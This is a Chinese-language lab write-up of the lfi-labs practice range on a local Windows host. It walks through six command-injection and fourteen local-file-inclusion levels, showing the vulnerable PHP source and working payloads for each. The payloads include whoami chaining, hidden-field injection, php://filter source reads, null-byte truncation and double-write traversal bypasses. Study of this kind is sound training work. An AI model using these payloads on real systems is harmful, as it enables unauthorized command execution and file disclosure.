---
title: lfi-labs 靶场
categories:
  - 2026极客
  - Web
tags:
  - LFI
  - 文件包含
  - 命令注入
  - 靶场
description: web 简单
abbrlink: 294e79c1
date: 2026-12-31 22:30:00
---

<!-- more -->

- 靶场为 lfi-labs，部署在本机 `http://127.0.0.1/lfi-labs-master/`
- 分两组：CMD 1–6 命令注入，LFI 1–14 文件包含；环境是 Windows

## 1. 命令注入

### CMD-1：直接执行 GET 参数

- 源码：

```php
<?php
system($_GET["cmd"]);
?>
```

- 表单用 GET 提交 `cmd`，输入直接进入 `system` 执行
- payload：`?cmd=whoami`

### CMD-2：直接执行 POST 参数

- 源码：`system($_POST["cmd"]);`
- 提交方式改为 POST，参数名仍是 `cmd`，payload 同上

### CMD-3：whois 参数拼接

- 页面提示 `will exec 'whois' with the arg specified in the GET parameter "domain"`
- 源码：

```php
system("/usr/bin/whois " . $_GET["domain"]);
```

- 命令参数由输入控制，和 SQL 注入类似，在 `domain` 里直接拼接需要的命令
- **Windows 命令行拼接符**
  - `|` 管道：前面命令的结果作为后面命令的输入
  - `||` 前面命令失败才执行后面
  - `&` 前面是否执行成功，后面都执行
  - `&&` 前面成功才执行后面
- 本机是 Windows，没有 `whois` 命令，把命令改成 `nslookup` 才能执行
- payload：`?domain=127.0.0.1+%26+whoami`，`+` 是空格，`%26` 是 `&`
- nslookup 先返回 `Address: 198.18.0.2`，随后的 `whoami` 输出 `q\25903`

![CMD-3 页面提示](cmd3-page.png)

![CMD-3 拼接 whoami](cmd3-whoami.png)

### CMD-4：whois POST 参数拼接

- 页面提示 `will exec 'whois' with the arg specified in the POST parameter "domain"`
- 源码：

```php
system("whois " . $_POST["domain"]);
```

- 和 CMD-3 相同，只是提交方式改为 POST，在 `domain` 里拼接命令

### CMD-5：隐藏参数 server 注入

- 页面提示 `not everything you need to inject is in a text input field ...`
- 源码：

```php
system("whois -h " . $_GET["server"] . " " . $_GET["domain"]);
```

- 表单除了 `domain` 文本框，还有一个 `server` 隐藏字段，默认 `whois.publicinterestregistry.net`
- 先尝试在 `User-Agent`、`X-Forwarded-For` 注入：开发者常在这两个头里检测访客信息，但本关注入点不在这里，失败
- 源码对 `domain` 有严格的正则过滤，必须是合法域名格式，在 domain 里拼 `%26 whoami` 会返回 `malformed domain name`
- `server` 是 `whois -h` 指定的 DNS 服务器，没有被检查，可以从这里注入
- 隐藏字段随表单一起提交，抓包能看到 `server`
- payload：

```text
?domain=example.com&server=1%20%26%20whoami
```

- 拼接后的命令：`whois -h 1 & whoami example.com`，`&` 让后面的 `whoami` 独立执行
- 参数之间用 `&` 分隔，命令里的 `&` 必须 URL 编码成 `%26`，否则会被当成第三个参数；空格写成 `%20`

![CMD-5 抓包看到隐藏字段 server](cmd5-request.png)

![CMD-5 Burp 重放响应](cmd5-burp.png)

![CMD-5 HackBar 发送并执行 whoami](cmd5-whoami.png)

### CMD-6：隐藏参数 server（POST）

- 同 CMD-5，提交方式改为 POST
- 源码：

```php
system("whois -h " . $_POST["server"] . " " . $_POST["domain"]);
```

- 用 Burp 抓包改 body，或在 HackBar 勾选 Use POST method
- POST body：

```text
domain=example.com&server=whois.publicinterestregistry.net %26 whoami
```

![CMD-6 Burp 修改 POST body](cmd6-burp.png)

![CMD-6 HackBar POST 提交](cmd6-post.png)

## 2. 文件包含

### LFI-1：目录穿越与伪协议读文件

- 页面提示 `will include the arg specified in the GET parameter "page"`
- 源码：

```php
include($_GET["page"]);
```

- 目录穿越用 `../` 返回上一级，但不能跨盘
- **跨盘读取**
  - 绝对路径：`?page=C:\windows\win.ini`
  - PHP 伪协议：`?page=php://filter/resource=C:\windows\win.ini`
- 读到 `win.ini` 内容：

![LFI-1 读 win.ini](lfi1-winini.png)

- 读源码需要 filter 编码：

```text
?page=php://filter/read=convert.base64-encode/resource=index.php
```

- **原理**
  - filter 将文件内容读取后按指定格式编码，base64 后 `<?php` 标签变形，PHP 引擎无法识别，于是把文件当普通文本输出
  - 非 PHP 文件可以不加编码直接读：`php://filter/resource=路径`
  - PHP 文件不加编码会被 include 当脚本执行，只看到输出看不到源码，所以读源码要加 `read=convert.base64-encode`
  - 回显的 base64 放到 Burp 解码器解码即得源码

### LFI-2：空字节截断绕过 .php 后缀

- 页面提示 `appends .php to end, escape with NULL byte %00`
- 源码：

```php
include("includes/".$_GET['library'].".php");
```

- 输入后面会被拼上 `.php` 破坏路径，用 `%00`（字符串结束符）截断，让后缀失效
- payload：`?library=../../../../../../windows/win.ini%00`
- 不加盘符 `C:`：从报错可知 include 是在 `includes/` 目录下找文件，填 `C:` 会直接报错
- **原理**
  - 相对路径默认在当前盘解析，靶场在 C 盘，`../` 退到根目录后 `windows/win.ini` 就是 `C:\windows\win.ini`，不写盘符也能跨目录读到
  - 加盘符后路径变成 `includes/C:...`，`includes/` 后跟冒号是非法目录名，反而报错
- 读靶场源码做不到：前面固定拼了 `includes/`，`php://filter` 伪协议必须出现在路径开头，被前缀挡住
- 读到 `win.ini`：

![LFI-2 空字节截断](lfi2-nullbyte.png)

### LFI-3：`/.` 绕过后缀检查

- 页面提示 `looks for .php at end - bypass by apending /. (slash plus dot)`
- 源码：

```php
if (substr($_GET['file'], -4, 4) != '.php')
    echo file_get_contents($_GET['file']);
else
    echo 'You are not allowed to see source files!'."\n";
```

- 结尾是 `.php` 提示无权查看源码，不是 `.php` 才读取文件
- 用本目录的 `/.` 掩盖 `.php`：

```text
?file=php://filter/read=convert.base64-encode/resource=index.php/.
```

- `/.` 表示当前目录，路径仍指向 `index.php`，但字面上末尾 4 个字符不是 `.php`，检查通过
- 回显 base64，解码得到源码：

![LFI-3 读源码](lfi3-filter.png)

### LFI-4：前后拼接下的空字节截断

- 页面提示 `appends .php to end, defeat with NULL byte %00`
- 源码：

```php
include('includes/class_'.addslashes($_GET['class']).'.php');
```

- 输入前后各拼 `includes/class_` 和 `.php`
- 用 `%00` 截断后面的 `.php`
- 路径里的 `class_..` 是不存在的目录，会被跳过继续向后解析，`../` 仍然能逐级上跳
- 本地环境问题：`%00` 被 `addslashes` 转义成 `\0`，截断失效；修复后成功
- payload：`?class=../../../../../../../../../../../../windows/win.ini%00`

![LFI-4 空字节截断](lfi4-nullbyte.png)

### LFI-5：str_replace 双写绕过

- 页面提示 `strips prepended "../" strings, must encode / with %2f`
- 源码：

```php
$file = str_replace('../', '', $_GET['file']);
include("pages/$file");
```

- 原思路是把 `/` 编码成 `%2f`，写成 `..%2f` 绕过删除
- 环境问题：PHP 脚本执行前就把 `%2f` 解码成 `/` 了，`str_replace` 直接命中删除，绕过失败
- 改用双写：`....//` 被删掉中间的 `../` 后，剩下的拼起来正好是 `../`
- payload：

```text
?file=....//....//....//....//....//....//....//....//windows/win.ini
```

![LFI-5 双写绕过](lfi5-double-write.png)

### LFI-6：POST 包含与读源码

- 页面提示 `will include the arg specified in the POST parameter "page"`
- 源码：

```php
include($_POST["page"]);
```

- 改为 POST 提交，HackBar 勾选 Use POST method
- 直接读文件，body：`page=C:/windows/win.ini`

![LFI-6 POST 读 win.ini](lfi6-post.png)

- 读源码，body：`page=php://filter/read=convert.base64-encode/resource=index.php`，回显 base64

![LFI-6 伪协议读源码](lfi6-filter.png)

### LFI-7：POST 空字节截断

- 同 LFI-2，提交方式改为 POST，参数名 `library`，源码 `include("includes/".$_POST['library'].".php");`
- POST body：`library=../../../../../../windows/win.ini%00`，`%00` 截断后面拼接的 `.php`
- 读到 `win.ini`：

![LFI-7 POST 空字节截断](lfi7-nullbyte.png)

### LFI-8：POST 后缀检查绕过

- 同 LFI-3，提交方式改为 POST，参数名 `file`
- POST body：`file=php://filter/read=convert.base64-encode/resource=index.php/.`
- 末尾 `/.` 避开 `.php` 检查，回显 base64

![LFI-8 POST 读源码](lfi8-filter.png)

### LFI-9：POST 空字节截断（前后拼接）

- 同 LFI-4，提交方式改为 POST，参数名 `class`，源码 `include('includes/class_'.addslashes($_POST['class']).'.php');`
- POST body：`class=../../../../../../../../../../../../windows/win.ini%00`，用 `%00` 截断 `.php` 后缀

![LFI-9 构造请求](lfi9-request.png)

- 换 `class=../../../../README.md%00` 读靶场根目录的 `README.md`，回显全文，说明包含成功

![LFI-9 读 README 回显](lfi9-readme.png)

### LFI-10：POST 双写绕过

- 同 LFI-5，提交方式改为 POST，参数名 `file`
- 源码：`$file = str_replace('../', '', $_POST['file']); include("pages/$file");`
- POST body：

```text
file=....//....//....//....//....//....//....//....//windows/win.ini
```

![LFI-10 POST 双写绕过](lfi10-double-write.png)

### LFI-11：隐藏参数 stylepath（POST）

- 页面提示 `not everything you need to play with is in a text field`
- 抓包发现表单多了一个 `style` 参数，但 PHP 实际读的是 `stylepath`
- 前端源码：

```html
<input type="text" name="file">
<input type="hidden" name="style" name="stylepath">
```

- 后端源码：

```php
include($_POST['stylepath']);
```

- 同一个 input 写了两个 `name`，浏览器只取第一个 `style`，正常提交只有 `file=1&style=`，`stylepath` 一直没值
- 请求里手动补 `stylepath=C:/windows/win.ini`，读到文件

![LFI-11 抓包只有 style](lfi11-burp.png)

![LFI-11 手动补 stylepath](lfi11-stylepath.png)

### LFI-12：隐藏参数 stylepath（GET）

- 同 LFI-11，改为 GET 请求，后端源码 `include($_GET['stylepath']);`
- 抓包只有 `?file=1&style=`，`stylepath` 同样是隐藏字段名
- 手动改成 `?file=1&stylepath=C:/windows/win.ini`，回显 `win.ini`

![LFI-12 抓包只有 style](lfi12-burp.png)

![LFI-12 手动补 stylepath](lfi12-stylepath.png)

### LFI-13：GET 双写绕过

- 页面提示 `think about simple strategies to deal with directory traversal`
- 源码同 LFI-5，GET 传 `file`，`str_replace('../', '', ...)` 后拼接 `pages/`
- payload：

```text
?file=....//....//....//....//....//....//....//....//windows/win.ini
```

![LFI-13 双写绕过](lfi13-double-write.png)

### LFI-14：POST 双写绕过

- 同 LFI-13，改为 POST 提交，源码用 `$_POST['file']`
- POST body：

```text
file=....//....//....//....//....//....//....//....//windows/win.ini
```

![LFI-14 POST 双写绕过](lfi14-post.png)
